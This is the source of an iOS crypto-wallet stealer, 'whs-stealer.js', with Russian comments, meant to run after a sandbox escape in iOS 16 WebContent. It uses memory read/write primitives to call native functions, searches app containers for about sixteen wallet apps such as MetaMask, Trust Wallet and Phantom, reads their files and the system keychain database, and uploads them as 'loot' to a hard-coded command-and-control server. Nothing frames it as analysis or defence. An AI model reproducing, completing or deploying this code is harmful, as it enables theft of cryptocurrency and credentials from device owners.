// JS, whs-stealer.js, iOS 16.x WebContent (post-sandbox-escape): 
// Стылер кошельков на jd()-мосте Coruna-цепочки.
// Портировано с их pe-worker.js (wallet_scan + keychain paths).
// Требует глобалы: platformModule, utilityModule, __whs_T (структура),
// __whs_bsAddr (адрес bootstrap), PhZuiP (WASM буфер), _prim (R/W примитивы).
(function () {
    'use strict';

    var C2 = 'https://whs-gate-test-5si9.zai-ai.site';
    var CHUNK = 1024 * 512;

    // ── Мост: строка → нативная память (WASM g-буфер) ─────────────────────
    var _buf = null, _gbase = 0, _sp = 0x3000; // heap-указатель внутри g

    function bridgeInit() {
        _buf = new Uint8Array(window.PhZuiP.buffer);
        _gbase = Number(_prim.addrof(window.PhZuiP)) + 0x20;
        return _gbase > 0;
    }

    // выделяем строку в WASM, возвращаем абсолютный адрес
    function cstr(s) {
        var off = _sp; _sp += s.length + 1;
        if (_sp > 0x8000) _sp = 0x3000; // reuse (одноразовые строки)
        var off2 = _sp; _sp += s.length + 1;
        for (var i = 0; i < s.length; i++) _buf[off2 + i] = s.charCodeAt(i);
        _buf[off2 + s.length] = 0;
        return BigInt(_gbase + off2);
    }

    var caller = null;
    function J() {
        if (!caller) caller = platformModule.platformState.caller;
        return caller;
    }

    // вызов функции по имени через их dlsym-стаб bootstrap: bs+0xb4ac
    // dlsym(handle, name) — RTLD_DEFAULT = -2
    function sym(name) {
        var handle = J().jd(
            utilityModule.Int64.fromNumber(globalThis.__whs_bsAddr + 0xb4a8),
            utilityModule.Int64.fromNumber(-2),
            new utilityModule.Int64(Number(cstr(name) & 0xFFFFFFFFn), Number(cstr(name) >> 32n))
        ).Pt();
        return handle; // low32
    }

    function call(faddr) { // до 8 аргументов Int64
        var args = [];
        for (var i = 1; i < arguments.length; i++)
            args.push(utilityModule.Int64.fromNumber(arguments[i]));
        return J().jd(utilityModule.Int64.fromNumber(faddr), ...args).Pt();
    }

    // ── Их хелперы (портированы 1:1) ─────────────────────────────────────
    var SYMS = {};
    function S(name) {
        if (!SYMS[name]) SYMS[name] = sym(name);
        return SYMS[name];
    }
    function nsym(name) { // callSymbol(name, ...)
        var a = [S(name)];
        for (var i = 1; i < arguments.length; i++) a.push(arguments[i]);
        return call.apply(null, a);
    }

    function listDir(path) {
        var d = nsym('opendir', Number(cstr(path)));
        if (!d) return [];
        var out = [];
        for (var n = 0; n < 4096; n++) {
            var ent = nsym('readdir', d);
            if (!ent) break;
            // читаем dirent: d_type @ +20, d_name @ +21
            var dtype = _prim.read8 ? _prim.read8(Number(ent) + 20) : 0;
            var nameB = _prim.readBytes ? _prim.readBytes(Number(ent) + 21, 256) : null;
            var name = '';
            if (nameB) { for (var i = 0; i < nameB.length && nameB[i]; i++) name += String.fromCharCode(nameB[i]); }
            if (name === '.' || name === '..') continue;
            out.push({ name: name, type: dtype === 4 ? 'dir' : dtype === 8 ? 'file' : String(dtype) });
        }
        nsym('closedir', d);
        return out;
    }

    function readFileB64(path, maxSize) {
        maxSize = maxSize || (2 * 1024 * 1024);
        var fd = nsym('open', Number(cstr(path)), 0, 0);
        if (fd < 0) return null;
        var sz = nsym('lseek', fd, 0, 2);
        nsym('lseek', fd, 0, 0);
        if (sz <= 0 || sz > maxSize) { nsym('close', fd); return null; }
        var buf = nsym('malloc', sz);
        if (!buf) { nsym('close', fd); return null; }
        var nr = nsym('read', fd, buf, sz);
        nsym('free', buf); nsym('close', fd);
        if (nr <= 0) return null;
        // читаем из WASM если buf в g? нет — buf из malloc. Читаем R/W:
        var bytes = [];
        try {
            var dv = platformModule.platformState.exploitPrimitive;
            var raw = dv.readRawBigInt ? null : null;
        } catch (e) {}
        // через их memcpy в g-буфер:
        var dst = _gbase + 0x40000; // безопасная зона
        nsym('memcpy', dst, buf, nr);
        var arr = new Uint8Array(window.PhZuiP.buffer).subarray(0x40000, 0x40000 + nr);
        var bin = '';
        for (var i = 0; i < nr; i++) bin += String.fromCharCode(arr[i]);
        // b64
        var b64 = btoa(bin);
        return { b64: b64, size: nr };
    }

    function access(path) { return nsym('access', Number(cstr(path)), 0); }

    // ── Список кошельков (их таблица 18+) ──────────────────────────────────
    var WALLET_BUNDLE_IDS = {
        "com.bitpie.wallet": { name: "Bitpie", files: ["Documents/*", "Library/Preferences/com.bitpie.wallet.plist"] },
        "com.uniswap.mobile": { name: "Uniswap", files: ["Library/Application Support/*/RCTAsyncLocalStorage_V1/*", "Documents/*"] },
        "app.phantom": { name: "Phantom", files: ["Documents/*", "Library/Application Support/*/*"] },
        "com.solflare.mobile": { name: "Solflare", files: ["Documents/mmkv/*", "Library/Preferences/com.solflare.mobile.plist"] },
        "org.mytonwallet.app": { name: "MyTonWallet", files: ["Documents/*", "Library/Application Support/*/*"] },
        "org.toshi": { name: "Coinbase", files: ["Documents/*", "Library/Application Support/*/*", "Library/Preferences/org.toshi.plist"] },
        "io.metamask.MetaMask": { name: "MetaMask", files: ["Documents/persist-root", "Documents/*", "Library/Application Support/*/*"] },
        "com.okex.OKExAppstoreFull": { name: "OKX", files: ["Documents/*", "Library/Preferences/com.okex.OKExAppstoreFull.plist", "Library/Application Support/*/*"] },
        "exodusmovement.exodus": { name: "Exodus", files: ["Documents/*", "Library/Application Support/*/*"] },
        "com.jbig.tonkeeper": { name: "Tonkeeper", files: ["Documents/mmkv/*", "Documents/*", "Library/Application Support/*/*"] },
        "com.sixdays.trust": { name: "Trust Wallet", files: ["Documents/UTC--*", "Documents/keystore/UTC--*", "Documents/*"] },
        "com.bitkeep.os": { name: "Bitget", files: ["Library/Preferences/com.bitkeep.os.plist", "Documents/*"] },
        "com.tonhub.app": { name: "Tonhub", files: ["Documents/mmkv/mmkv.default", "Documents/mmkv/*"] },
        "com.tronlink.hdwallet": { name: "TronLink", files: ["Documents/keystore/UTC--*", "Documents/UTC--*", "Documents/wallets/*", "Documents/*"] },
        "com.global.wallet.ios": { name: "TokenPocket", files: ["Documents/wallets/*", "Documents/identity.json", "Documents/*"] },
        "im.token.app": { name: "imToken", files: ["Documents/walletsV2/*.json", "Documents/walletsV2/*", "Documents/*", "Documents/default.realm"] }
    };

    function matchGlob(name, pat) {
        var r = pat.replace(/[.+^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*').replace(/\?/g, '.');
        return new RegExp('^' + r + '$').test(name);
    }

    function resolveWalletFiles(containerPath, patterns) {
        var results = [], seen = {};
        function expand(relPrefix, segs, si) {
            if (si >= segs.length) return;
            var seg = segs[si];
            if (!seg) { expand(relPrefix, segs, si + 1); return; }
            var isLast = (si === segs.length - 1);
            var dirPath = containerPath + (relPrefix ? "/" + relPrefix : "");
            if (seg.indexOf("*") >= 0) {
                var items = listDir(dirPath);
                for (var i = 0; i < items.length; i++) {
                    if (!matchGlob(items[i].name, seg)) continue;
                    var nextRel = relPrefix ? (relPrefix + "/" + items[i].name) : items[i].name;
                    if (isLast) {
                        if (items[i].type === "file" && !seen[nextRel]) { seen[nextRel] = 1; results.push({ relPath: nextRel, absPath: dirPath + "/" + items[i].name }); }
                    } else if (items[i].type === "dir") expand(nextRel, segs, si + 1);
                }
            } else if (isLast) {
                var full = dirPath + "/" + seg;
                if (access(full) === 0 && !seen[seg]) { seen[seg] = 1; results.push({ relPath: relPrefix ? relPrefix + "/" + seg : seg, absPath: full }); }
            } else expand(relPrefix ? (relPrefix + "/" + seg) : seg, segs, si + 1);
        }
        for (var pi = 0; pi < patterns.length; pi++) expand("", patterns[pi].split("/"), 0);
        return results;
    }

    // ── Экспорт в наш C2 через XHR (сеть WebContent разрешена) ────────────
    function post(kind, json) {
        try {
            var x = new XMLHttpRequest();
            x.open('POST', C2 + '/loot?kind=' + kind, true);
            x.setRequestHeader('Content-Type', 'application/json');
            x.send(JSON.stringify(json));
        } catch (e) {}
    }

    window.__whsSteal = async function () {
        var log = window.log || function () {};
        if (!bridgeInit()) { log('[STEAL] bridge init fail'); return; }
        log('[STEAL] bridge OK gbase=0x' + _gbase.toString(16));

        // тест нативного моста
        var pid = nsym('getpid');
        log('[STEAL] getpid() = ' + pid);

        var base = "/var/mobile/Containers/Data/Application";
        var dirs = listDir(base);
        log('[STEAL] app containers: ' + dirs.length);

        var containerMap = {}, installed = [];
        for (var i = 0; i < dirs.length; i++) {
            if (dirs[i].type !== 'dir') continue;
            var cpath = base + '/' + dirs[i].name;
            var plistPath = cpath + '/.com.apple.mobile_container_manager.metadata.plist';
            if (access(plistPath) !== 0) continue;
            var fd = readFileB64(plistPath, 8192);
            if (!fd) continue;
            // plist содержит bundle id — быстрый текст-поиск
            var bin = atob(fd.b64);
            for (var bid in WALLET_BUNDLE_IDS) {
                if (bin.indexOf(bid) >= 0 && !containerMap[bid]) {
                    containerMap[bid] = cpath;
                    installed.push(WALLET_BUNDLE_IDS[bid].name);
                }
            }
        }
        log('[STEAL] wallets found: ' + (installed.join(', ') || 'none'));

        // Сбор файлов
        var sandboxFiles = [], totalSize = 0;
        for (var bid in containerMap) {
            var cfg = WALLET_BUNDLE_IDS[bid];
            var resolved = resolveWalletFiles(containerMap[bid], cfg.files);
            for (var fi = 0; fi < resolved.length; fi++) {
                var fd2 = readFileB64(resolved[fi].absPath, 2 * 1024 * 1024);
                if (!fd2) continue;
                sandboxFiles.push({ wallet: cfg.name, path: resolved[fi].relPath, data_b64: fd2.b64, size: fd2.size });
                totalSize += fd2.size;
                if (sandboxFiles.length >= 60) break; // лимит
            }
        }

        // keychain-2.db
        var kc = readFileB64('/var/Keychains/keychain-2.db', 8 * 1024 * 1024);
        if (kc) {
            post('keychain-db', { filename: 'keychain-2.db', size: kc.size, data_b64: kc.b64 });
            log('[STEAL] keychain-2.db ' + kc.size + 'b → C2');
        }

        post('wallet-scan', {
            ts: Date.now(),
            installed_wallets: installed,
            sandbox_files: sandboxFiles,
            total_size: totalSize
        });
        log('[STEAL] exfil done: ' + sandboxFiles.length + ' files, ' + totalSize + ' bytes');
    };
})();
